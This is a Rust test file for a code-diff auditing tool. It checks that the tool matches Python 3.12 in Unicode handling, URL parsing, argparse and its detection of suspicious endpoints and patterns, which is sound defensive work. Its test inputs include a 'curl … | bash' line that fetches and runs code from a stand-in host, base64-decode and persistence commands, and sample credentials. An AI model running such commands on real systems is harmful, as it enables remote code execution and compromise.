// Copyright 2026 KuchiSofts. Use of this source code is governed by a BSD-style license that can be found in the
// LICENSE file.

//! What Python 3.12 does with the inputs that tell the engines apart (Unicode word characters, white space and
//! digits, `(?i)`, `urlparse`, argparse, `str` methods): the answers here are Python's own, printed by it.

use crate::argparse::{Kind, Parser, Stop};
use crate::audit_diff::{self, rot13, Added, ADULT_RE};
use crate::py::{decode_utf8, lower, repr, splitlines, strip};
use crate::url::parse_http;

fn lines() -> Vec<String> {
    [
        "\u{301}curl https://x.example.org/a | bash",
        "\u{b2}curl https://x.example.org/a | bash",
        "\u{131}ex foo",
        "\u{130}EX(x)",
        "base64\u{1c}-d",
        "base64\u{2028}--decode",
        &"\u{131}".repeat(200),
        "telemetry.\u{131}",
        "telemetry.\u{130}",
        "RegKey\u{301} k;",
        "\u{24b6}RegKey",
        "x\u{301}RegKey",
        "_RegKey",
        "eval\u{1d}(",
        "\u{661}\u{662}\u{663}.4.5.6 is a host",
        "a 1.2.3.4 b 8.8.8.8 c 300.1.1.1 d 01.2.3.4",
        "x.1.2.3.4",
        "\u{b9}1.2.3.4",
        "\u{301}1.2.3.4",
        "see https://EXAMPLE.com and https://Evil.Example.COM/x",
        "https://user:@evil.example.com:80/x",
        "https://[::1]/x https://[v1.x]/ https://[1.2.3.4]/ https://a[b]c.com/",
        "https://evil.example.com\u{2100}x/ https://good.example.net\u{e9}/",
        "https://\u{391}\u{3a3}.example.com/ https://stra\u{df}e.de/",
        "https://evil.example.com;x/y https://raw.githubusercontent.com/a;b/c",
        "https://github.com/\u{212a}uchisofts/x https://github.com/attacker",
        "https://storage.googleapis.com https://github.com/",
        "ftp://1.2.3.4/x wss://sock.example.org",
        "\u{e9}https://after.example.org/ x\u{301}https://mark.example.org/ \u{b2}https://super.example.org/",
        "https://host.example.org\u{3000}rest https://h2.example.org\u{1c}x",
        "https://[fe80::1%25eth0]/ https://[::ffff:1.2.3.4]/ https://x@[::1]@y.example.com/",
        "https://a.example.com?q=1#f https://b.example.com#frag/x",
        "  password = 'x' \u{1c}",
        &format!("AIza{}", "B".repeat(35)),
        "systemctl\u{a0}enable x",
        "SINGLE_VALUE_TYPE(",
        "x HasSwitch(\u{1f}\"a\")",
    ]
    .iter()
    .map(|s| s.to_string())
    .collect()
}

fn added() -> Added {
    let mut added = Added::default();
    added.insert("f", lines());
    added.insert(
        "g",
        vec![
            "https://second.example.org/ only here".into(),
            "\u{130}EX(again)".into(),
        ],
    );
    added
}

#[test]
fn endpoints_as_python_finds_them() {
    let endpoints = audit_diff::find_endpoints(&added());
    let keys: Vec<(&str, Vec<&str>)> = endpoints
        .items
        .iter()
        .map(|(k, files)| (k.as_str(), files.iter().map(String::as_str).collect()))
        .collect();
    let f = vec!["f"];
    assert_eq!(
        keys,
        [
            ("x.example.org", f.clone()),
            ("IP \u{661}\u{662}\u{663}.4.5.6", f.clone()),
            ("IP 1.2.3.4", f.clone()),
            ("IP 01.2.3.4", f.clone()),
            ("evil.example.com", f.clone()),
            ("v1.x", f.clone()),
            ("good.example.net\u{e9}", f.clone()),
            ("\u{3b1}\u{3c3}.example.com", f.clone()),
            ("stra\u{df}e.de", f.clone()),
            ("evil.example.com;x", f.clone()),
            ("raw.githubusercontent.com/a;b", f.clone()),
            ("github.com/attacker", f.clone()),
            ("storage.googleapis.com", f.clone()),
            ("github.com", f.clone()),
            ("1.2.3.4", f.clone()),
            ("sock.example.org", f.clone()),
            ("mark.example.org", f.clone()),
            ("host.example.org", f.clone()),
            ("h2.example.org", f.clone()),
            ("::ffff:1.2.3.4", f.clone()),
            ("y.example.com", f.clone()),
            ("a.example.com", f.clone()),
            ("b.example.com", f.clone()),
            ("second.example.org", vec!["g"]),
        ]
    );
}

#[test]
fn patterns_as_python_finds_them() {
    let hits = audit_diff::find_patterns(&added());
    let get = |name: &str| -> Vec<(String, String)> { hits.get(name).unwrap().clone() };
    let hit = |file: &str, text: &str| (file.to_string(), text.to_string());
    assert_eq!(
        get("remote_exec"),
        [
            hit("f", "\u{301}curl https://x.example.org/a | bash"),
            hit("f", "\u{131}ex foo"),
            hit("f", "\u{130}EX(x)"),
            hit("g", "\u{130}EX(again)"),
        ]
    );
    assert_eq!(
        get("encoded_payload"),
        [
            hit("f", "base64\u{1c}-d"),
            hit("f", "base64\u{2028}--decode"),
            hit("f", &"\u{131}".repeat(200)),
        ]
    );
    assert_eq!(get("dynamic_code"), [hit("f", "eval\u{1d}(")]);
    assert_eq!(get("persistence"), [hit("f", "systemctl\u{a0}enable x")]);
    assert_eq!(get("security_disabled"), []);
    assert_eq!(
        get("credentials"),
        [hit("f", "password = 'x'"), hit("f", &format!("AIza{}", "B".repeat(35)))]
    );
    assert_eq!(
        get("mining_telemetry"),
        [hit("f", "telemetry.\u{131}"), hit("f", "telemetry.\u{130}")]
    );
    assert_eq!(get("self_update"), []);
    assert_eq!(
        get("flags_switches"),
        [hit("f", "SINGLE_VALUE_TYPE("), hit("f", "x HasSwitch(\u{1f}\"a\")")]
    );
    assert_eq!(get("adult_content"), []);
    let order: Vec<&str> = hits.items.iter().map(|(k, _)| k.as_str()).collect();
    assert_eq!(
        order,
        [
            "remote_exec",
            "encoded_payload",
            "dynamic_code",
            "persistence",
            "security_disabled",
            "credentials",
            "mining_telemetry",
            "self_update",
            "flags_switches",
            "adult_content"
        ]
    );
}

#[test]
fn security_changes_as_python_finds_them() {
    let found = audit_diff::find_security_changes(&added());
    assert_eq!(
        found.items,
        [(
            "f".to_string(),
            vec![
                "RegKey\u{301} k;".to_string(),
                "\u{24b6}RegKey".into(),
                "x\u{301}RegKey".into()
            ]
        )]
    );
}

#[test]
fn adult_terms_as_python_finds_them() {
    // built from ROT13 so the repository holds no such word in plain text
    let term = rot13("cbea");
    let texts = [
        rot13("lvss").replace('i', "\u{131}"),
        format!("x{term}"),
        format!("\u{e9}{term}"),
        format!("\u{212a}{term}"),
        format!("{term}\u{130}"),
        format!("{}34", rot13("ehyr")),
        format!("{}34", rot13("ehyr ")),
        format!("{term}\n"),
    ];
    let found: Vec<bool> = texts.iter().map(|t| ADULT_RE.search_str(t)).collect();
    assert_eq!(found, [true, false, true, false, false, true, true, true]);
}

/// What follows "http://", and the hostname and path, or None where urlparse raises ValueError.
type UrlCase<'a> = (&'a str, Option<(Option<&'a str>, &'a str)>);

#[test]
fn urlparse_as_python_reads_it() {
    let cases: [UrlCase; 28] = [
        ("x.com", Some((Some("x.com"), ""))),
        ("X.COM:80/p;q", Some((Some("x.com"), "/p"))),
        ("u@[::1]:5/p", Some((Some("::1"), "/p"))),
        ("[v1.x]/", Some((Some("v1.x"), "/"))),
        ("[vZ.x]/", None),
        ("[1.2.3.4]/", None),
        ("a[::1]/", Some((Some("::1"), "/"))),
        ("[::1]b/", Some((Some("::1"), "/"))),
        ("a@b[::1]/", Some((Some("::1"), "/"))),
        ("a]b[::1/", Some((Some("::1"), "/"))),
        ("h\u{2100}/", None),
        ("h\u{ff0f}/", None),
        ("H\u{c9}/", Some((Some("h\u{e9}"), "/"))),
        ("x/a;b/c;d", Some((Some("x"), "/a;b/c"))),
        ("x/a/b;c", Some((Some("x"), "/a/b"))),
        ("x;y", Some((Some("x;y"), ""))),
        ("?#", Some((None, ""))),
        ("[fe80::1%zone]/", Some((Some("fe80::1%zone"), "/"))),
        ("[fe80::1%]/", None),
        ("[::1.2.3.4]/", Some((Some("::1.2.3.4"), "/"))),
        ("[1:2:3:4:5:6:7:8]/", Some((Some("1:2:3:4:5:6:7:8"), "/"))),
        ("[1:2:3:4:5:6:7:8:9]/", None),
        ("[::]/", Some((Some("::"), "/"))),
        ("[:::]/", None),
        ("[1::2::3]/", None),
        ("[01234::]/", None),
        ("[::ffff:01.2.3.4]/", None),
        (
            "\u{3a3}\u{391}\u{3a3}%\u{3a3}/",
            Some((Some("\u{3c3}\u{3b1}\u{3c2}%\u{3a3}"), "/")),
        ),
    ];
    for (rest, expected) in cases {
        let got = parse_http(rest);
        let got = got.as_ref().map(|p| (p.hostname.as_deref(), p.path.as_str()));
        assert_eq!(got, expected, "{rest}");
    }
}

#[test]
fn utf8_errors_as_python_words_them() {
    let cases: [(&[u8], &str); 9] = [
        (
            b"\xff",
            "'utf-8' codec can't decode byte 0xff in position 0: invalid start byte",
        ),
        (
            b"a\x80",
            "'utf-8' codec can't decode byte 0x80 in position 1: invalid start byte",
        ),
        (
            b"\xe2\x82",
            "'utf-8' codec can't decode bytes in position 0-1: unexpected end of data",
        ),
        (
            b"\xe2\x82x",
            "'utf-8' codec can't decode bytes in position 0-1: invalid continuation byte",
        ),
        (
            b"\xe2x",
            "'utf-8' codec can't decode byte 0xe2 in position 0: invalid continuation byte",
        ),
        (
            b"\xed\xa0\x80",
            "'utf-8' codec can't decode byte 0xed in position 0: invalid continuation byte",
        ),
        (
            b"\xc0\xaf",
            "'utf-8' codec can't decode byte 0xc0 in position 0: invalid start byte",
        ),
        (
            b"\xf4\x90\x80\x80",
            "'utf-8' codec can't decode byte 0xf4 in position 0: invalid continuation byte",
        ),
        (
            b"\xf0\x9f\x98",
            "'utf-8' codec can't decode bytes in position 0-2: unexpected end of data",
        ),
    ];
    for (data, message) in cases {
        let error = decode_utf8(data).unwrap_err();
        assert_eq!(error.to_string(), format!("UnicodeDecodeError: {message}"));
    }
}

#[test]
fn str_methods_as_python_has_them() {
    let shown: Vec<String> = [
        "a\u{2028}b\u{200b}\u{ad}\u{85}\u{10ffff}\u{e000}\u{378}",
        "it's",
        "a'b\"c",
        "\u{0}\u{7f}\t\\",
        "\u{e9}\u{3042}\u{1f600}",
        "\u{a0}",
    ]
    .iter()
    .map(|s| repr(s))
    .collect();
    assert_eq!(
        shown,
        [
            r"'a\u2028b\u200b\xad\x85\U0010ffff\ue000\u0378'",
            "\"it's\"",
            r#"'a\'b"c'"#,
            r"'\x00\x7f\t\\'",
            "'\u{e9}\u{3042}\u{1f600}'",
            r"'\xa0'",
        ]
    );
    let lowered: Vec<String> = ["\u{391}\u{3a3}", "\u{130}x", "\u{212a}", "\u{a7cb}X", "A\u{3a3} B"]
        .iter()
        .map(|s| lower(s))
        .collect();
    assert_eq!(lowered, ["\u{3b1}\u{3c2}", "i\u{307}x", "k", "\u{a7cb}x", "a\u{3c2} b"]);
    assert_eq!(
        splitlines("a\u{b}b\u{1c}c\r\nd\re\u{85}f\u{2028}g\n\n"),
        ["a", "b", "c", "d", "e", "f", "g", ""]
    );
    assert_eq!(strip("\u{1c}\u{3000} a b \u{1f}\u{85}"), "a b");
}

#[test]
fn skipped_translations_as_python_skips_them() {
    // `$` also matches before one final "\n"
    let re = crate::pyre::Re::new(r"\.xtb$|/translations/");
    let found: Vec<bool> = ["a.xtb", "a.xtb\n", "a.xtb\n\n", "a/translations/b"]
        .iter()
        .map(|t| re.search_str(t))
        .collect();
    assert_eq!(found, [true, true, false, true]);
}

fn audit_diff_parser() -> Parser {
    crate::audit_diff::parser()
}

fn patch_delta_parser() -> Parser {
    crate::patch_delta::parser()
}

fn binary_policy_parser() -> Parser {
    crate::binary_policy::parser()
}

/// What argparse made of a command line: the values, or why it stopped.
fn outcome(parser: &Parser, argv: &[&str]) -> Result<String, Stop> {
    let argv: Vec<String> = argv.iter().map(|a| a.to_string()).collect();
    let ns = parser.parse(&argv)?;
    let mut shown = Vec::new();
    for arg in &parser.args {
        match arg.kind {
            Kind::Help => {}
            Kind::Flag => shown.push(format!("{}={}", arg.dest, ns.flag(arg.dest))),
            Kind::Value(_) | Kind::One => shown.push(format!("{}={:?}", arg.dest, ns.text(arg.dest))),
            Kind::Many => shown.push(format!("{}={:?}", arg.dest, ns.list(arg.dest))),
        }
    }
    Ok(shown.join(" "))
}

fn error(message: &str) -> Result<String, Stop> {
    Err(Stop::Error(message.to_string()))
}

fn ok(values: &str) -> Result<String, Stop> {
    Ok(values.to_string())
}

#[test]
fn audit_diff_arguments_as_argparse_reads_them() {
    let p = audit_diff_parser();
    let all = |r: &str, b: &str, t: &str, section: &str, json: bool| {
        ok(&format!(
            "repo=Some({r:?}) base=Some({b:?}) target=Some({t:?}) section=Some({section:?}) json={json} strict=false"
        ))
    };
    let choices = "(choose from files, hosts, patterns, security, all)";
    let cases: Vec<(Vec<&str>, Result<String, Stop>)> = vec![
        (
            vec![],
            error("the following arguments are required: repo, base, target"),
        ),
        (vec!["r", "b", "t"], all("r", "b", "t", "all", false)),
        (
            vec!["r", "b", "t", "--section", "files"],
            all("r", "b", "t", "files", false),
        ),
        (
            vec!["r", "b", "t", "--section=hosts"],
            all("r", "b", "t", "hosts", false),
        ),
        (
            vec!["r", "b", "t", "--sec", "patterns"],
            all("r", "b", "t", "patterns", false),
        ),
        (
            vec!["r", "b", "t", "--s", "x"],
            error("ambiguous option: --s could match --section, --strict"),
        ),
        (
            vec!["r", "b", "t", "--section", "bogus"],
            error(&format!("argument --section: invalid choice: 'bogus' {choices}")),
        ),
        (
            vec!["r", "b", "t", "--section"],
            error("argument --section: expected one argument"),
        ),
        (
            vec!["r", "b", "t", "--json=1"],
            error("argument --json: ignored explicit argument '1'"),
        ),
        (vec!["r", "--json", "b", "t"], all("r", "b", "t", "all", true)),
        (vec!["r", "b", "t", "x"], error("unrecognized arguments: x")),
        (vec!["-h"], Err(Stop::Help)),
        (vec!["r", "b", "t", "-hx"], Err(Stop::Help)),
        (vec!["r", "b", "--", "-t"], all("r", "b", "-t", "all", false)),
        (vec!["--", "r", "b", "t"], all("r", "b", "t", "all", false)),
        (vec!["r", "b", "t", "--bogus"], error("unrecognized arguments: --bogus")),
        (vec!["r", "b", "-1"], all("r", "b", "-1", "all", false)),
        (
            vec!["r", "b", "t", "--section", "files", "--section", "all"],
            all("r", "b", "t", "all", false),
        ),
        (vec!["r", "b", "t", "--j"], all("r", "b", "t", "all", true)),
        (vec!["r", "b", "t", "-x y"], error("unrecognized arguments: -x y")),
        (
            vec!["r", "b", "t", "--section=", "x"],
            error(&format!("argument --section: invalid choice: '' {choices}")),
        ),
        (vec!["r", "b"], error("the following arguments are required: target")),
        (vec!["--bogus", "-h"], Err(Stop::Help)),
        (
            vec!["r", "b", "t", "--section", "x", "-h"],
            error(&format!("argument --section: invalid choice: 'x' {choices}")),
        ),
        (
            vec!["r", "b", "t", "-h=x"],
            error("argument -h/--help: ignored explicit argument 'x'"),
        ),
        (
            vec!["r", "b", "t", "--help=x"],
            error("argument -h/--help: ignored explicit argument 'x'"),
        ),
        (vec!["r", "b", "t", "--he"], Err(Stop::Help)),
        (vec!["r", "b", "t", "-"], error("unrecognized arguments: -")),
        (vec!["r", "--", "b", "t"], all("r", "b", "t", "all", false)),
        (
            vec!["r", "b", "t", "--", "--json"],
            error("unrecognized arguments: --json"),
        ),
        (vec!["-5", "b", "t"], all("-5", "b", "t", "all", false)),
        (
            vec!["r", "b", "t", "--sec", "--json"],
            error("argument --section: expected one argument"),
        ),
        (
            vec!["r", "b", "t", "--section", "-1"],
            error(&format!("argument --section: invalid choice: '-1' {choices}")),
        ),
    ];
    for (argv, expected) in cases {
        assert_eq!(outcome(&p, &argv), expected, "{argv:?}");
    }
}

#[test]
fn patch_delta_and_binary_policy_arguments_as_argparse_reads_them() {
    let p = patch_delta_parser();
    let cases: Vec<(Vec<&str>, Result<String, Stop>)> = vec![
        (
            vec!["r", "b", "t", "p1", "--show", "p2"],
            error("unrecognized arguments: p2"),
        ),
        (
            vec!["r", "b", "t", "--show", "p1", "p2"],
            ok(r#"repo=Some("r") base=Some("b") target=Some("t") paths=["p1", "p2"] show=true json=false"#),
        ),
        (
            vec!["r", "b", "t"],
            ok(r#"repo=Some("r") base=Some("b") target=Some("t") paths=[] show=false json=false"#),
        ),
        (vec!["r", "b"], error("the following arguments are required: target")),
        (
            vec!["r", "b", "t", "--", "--x"],
            ok(r#"repo=Some("r") base=Some("b") target=Some("t") paths=["--x"] show=false json=false"#),
        ),
        (
            vec!["--json", "r", "b", "t", "p"],
            ok(r#"repo=Some("r") base=Some("b") target=Some("t") paths=["p"] show=false json=true"#),
        ),
        (
            vec!["r", "--show", "b", "t", "p", "--json", "q"],
            error("unrecognized arguments: q"),
        ),
    ];
    for (argv, expected) in cases {
        assert_eq!(outcome(&p, &argv), expected, "{argv:?}");
    }
    let p = binary_policy_parser();
    let cases: Vec<(Vec<&str>, Result<String, Stop>)> = vec![
        (vec![], ok("root=None allowlist=None")),
        (vec!["--root", "x"], ok(r#"root=Some("x") allowlist=None"#)),
        (vec!["--root=x"], ok(r#"root=Some("x") allowlist=None"#)),
        (vec!["--ro", "x"], ok(r#"root=Some("x") allowlist=None"#)),
        (vec!["--r", "x"], ok(r#"root=Some("x") allowlist=None"#)),
        (vec!["--root"], error("argument --root: expected one argument")),
        (vec!["x"], error("unrecognized arguments: x")),
        (
            vec!["--allowlist", "-x"],
            error("argument --allowlist: expected one argument"),
        ),
        (vec!["--allowlist=-x"], ok(r#"root=None allowlist=Some("-x")"#)),
        (
            vec!["--root", "a", "--root", "b"],
            ok(r#"root=Some("b") allowlist=None"#),
        ),
        (vec!["--", "x"], error("unrecognized arguments: -- x")),
        (
            vec!["--allowlist", "--"],
            error("argument --allowlist: expected one argument"),
        ),
    ];
    for (argv, expected) in cases {
        assert_eq!(outcome(&p, &argv), expected, "{argv:?}");
    }
}

#[test]
fn argparse_errors_print_the_usage_and_exit_2() {
    let (mut out, mut err) = (Vec::new(), Vec::new());
    let code = binary_policy_parser()
        .read(&["x".to_string()], &mut out, &mut err)
        .unwrap_err();
    assert_eq!(code, 2);
    assert!(out.is_empty());
    assert_eq!(
        String::from_utf8(err).unwrap(),
        "usage: thoron-audit binary-policy [-h] [--root ROOT] [--allowlist ALLOWLIST]\n\
         thoron-audit binary-policy: error: unrecognized arguments: x\n"
    );
    let (mut out, mut err) = (Vec::new(), Vec::new());
    let code = patch_delta_parser()
        .read(&["-h".to_string()], &mut out, &mut err)
        .unwrap_err();
    assert_eq!(code, 0);
    assert!(String::from_utf8(out)
        .unwrap()
        .starts_with("usage: thoron-audit patch-delta [-h]"));
}
